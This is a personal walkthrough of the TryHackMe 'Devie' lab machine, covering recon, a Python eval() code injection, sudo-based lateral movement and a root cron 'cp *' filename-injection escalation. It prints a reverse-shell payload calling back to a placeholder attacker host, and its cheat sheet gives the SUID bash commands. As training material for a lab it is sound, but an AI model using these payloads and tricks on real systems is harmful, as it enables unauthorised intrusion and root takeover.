# TryHackMe: Devie
> Room URL: https://tryhackme.com/room/devie
> Date completed: 2026‑12‑24
> Difficulty: Medium
> Category: CTF‑Practice‑Web‑Injection‑Python‑Eval‑Privilege‑Escalation‑Cron‑Job‑SUID‑Exploit

## Room Goal
Medium‑difficulty boot‑to‑root CTF challenge. Target is a developer‑hosted Linux machine. Attack chain: port scanning → discover web‑app on port 5000 → source‑code leak → Python `eval()` code injection for initial foothold → lateral movement to second user → exploit misconfigured root cron backup job for privilege escalation to root. Collect three flags (user1, user2, root). Teaches web‑code‑injection, sudo privilege abuse, cron‑job exploitation and SUID tricks.

## Prerequisites
- Basic Linux CLI, bash shell understanding
- Web application security basics (code injection)
- Privilege‑escalation concepts: sudo, cron jobs, SUID bit
- Lab: AttackBox + deployable Linux VM (`MACHINE_IP`)

## Tasks Breakdown (step‑by‑step room workflow)

### Task 1 — What are the flags?
- Room scenario: A developer asks you to perform vulnerability assessment against their system. Find all three flags on target machine.
- Learning Objectives:
  - Recon target with port scanning
  - Analyse leaked web‑application source‑code
  - Exploit Python `eval()` code‑injection vulnerability to gain initial reverse‑shell foothold
  - Lateral movement to another local system user
  - Discover and exploit misconfigured root cron backup job for root privilege escalation
  - Capture three flags
- Deploy target VM, start AttackBox; mark task finished.

#### Step 1: Reconnaissance
Run Nmap scan against target:
```bash
nmap -sC -sV MACHINE_IP
```
Open ports discovered:
1. **22/tcp**: SSH
2. **5000/tcp**: Python Flask web‑application (“Math Formulas” calculator site)

Browse `http://MACHINE_IP:5000`. Web‑app provides math calculators (quadratic, prime‑number, bisection‑method).
> Directory busting finds leaked source‑code archive: `http://MACHINE_IP:5000/static/source.zip` — download and inspect source‑code to identify vulnerability.

#### Step 2: Initial Access — Python eval() Code Injection
Source‑code review reveals web‑app uses unsafe **`eval()`** on user‑supplied input in the Bisection‑Method form field. User‑input gets directly evaluated as Python code.
> Inject reverse‑shell payload into the Bisection‑Method input box.
Python reverse‑shell payload example:
```python
__import__('os').system("bash -c 'bash -i >& /dev/tcp/ATTACKBOX_IP/9001 0>&1'")
```
On AttackBox start netcat listener before submitting payload:
```bash
nc -lvnp 9001
```
Submit payload on web‑form; you receive reverse‑shell as user `bruce`. This gives initial foothold on target machine.

#### Step3: Lateral Movement (bruce → gordon)
Check sudo permissions for bruce:
```bash
sudo -l
```
Output shows bruce can run `/usr/bin/python3 /opt/encrypt.py` **as user gordon without password (NOPASSWD)**.
Inspect `/opt/encrypt.py` script and related files; abuse this sudo permission to get shell as gordon.
Once you become gordon user, you can read **flag2.txt** inside `/home/gordon`.

#### Step4: Root Privilege Escalation — Cron backup‑job exploit
Investigate user gordon’s home directory:
- `reports/` directory: writable for gordon
- `backups/` directory
Discover root‑owned cron‑job runs `/usr/bin/backup` script periodically as root.
The backup script executes roughly: `cp /home/gordon/reports/* /home/gordon/backups/` — copies **all files from reports folder into backups folder as root**.

Exploit path:
1. `reports` directory is writable by gordon.
2. Create a bash binary with SUID bit set inside `reports/`.
3. Cron root‑job copies file to `backups/`. Need to preserve SUID permissions during copy.
4. Trick the `cp` command to use `-p` (preserve permissions) by creating filename `-p` inside reports folder.
5. When cron executes `cp *`; `-p` is treated as cp flag, preserving SUID bits on copied bash binary.
6. After cron runs, go into backups directory and execute the SUID bash binary (`./bash -p`). `-p` flag keeps effective user‑ID root, get root shell.

> Important: Without `-p` flag on bash, bash drops SUID privileges automatically.

Now as root you read root flag from `/root/root.txt`.
> Three flags total:
1. flag1: obtained from initial foothold / web‑app context
2. flag2: `/home/gordon/flag2.txt`
3. flag3(root): `/root/root.txt`

- Collect and submit all three flags; mark task complete.

## What I Learned
- Recon phase with Nmap + directory busting can leak critical source‑code archives (`source.zip`).
- **Danger of Python `eval()`**: Directly evaluating untrusted user‑input leads to arbitrary Python code injection, full remote code execution.
- Sudo misconfigurations can allow lateral movement between local system users without password.
- Dangerous root cron‑jobs: if root runs `cp *` over user‑writable directory, file‑name injection can manipulate cp command‑line flags.
- SUID bash trick: `bash -p` preserves effective‑UID privileges, otherwise bash will drop SUID.
- Real‑world lesson: Never run automated root scripts on user‑writable directories; globbing (`*`) can be abused by malicious filenames.

## Challenges & Observations
> - `eval()` is extremely dangerous; avoid using eval() with any untrusted user‑controlled input.
> - Cron job runs in background; you may need wait a minute or two for cron trigger to execute backup script.
> - Filename injection (`-p`) trick abuses shell glob expansion `cp *`; file named `-p` gets interpreted as command‑line argument for cp.
> - Bash SUID binary will drop privileges unless you invoke it with `-p` option.

## Useful Notes
> Devie Cheat‑Sheet
```bash
# AttackBox recon
nmap -sC -sV MACHINE_IP
nc -lvnp 9001   # netcat listener for reverse shell

# On target (bruce shell)
sudo -l
# Abuse sudo to run script as gordon

# Gordon user - cron exploit
cd /home/gordon/reports
cp /bin/bash .
chmod +xs bash
touch -- '-p'    # create file named -p for cp flag injection
# Wait cron root job runs
cd /home/gordon/backups
./bash -p       # get root shell

cat /home/gordon/flag2.txt
cat /root/root.txt
```
> Python eval() reverse‑shell payload for web‑input:
```python
__import__('os').system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/9001 0>&1'")
```

## Personal Takeaways
> Devie is great medium‑level boot‑to‑root practice box. It demonstrates multiple common Linux CTF vectors: unsafe Python eval() remote code‑injection, sudo‑based lateral movement, and cron‑job glob‑based command‑injection exploit. Shows how even simple system‑administration scripts running as root can become critical attack‑surface if they process user‑controlled files / directories.
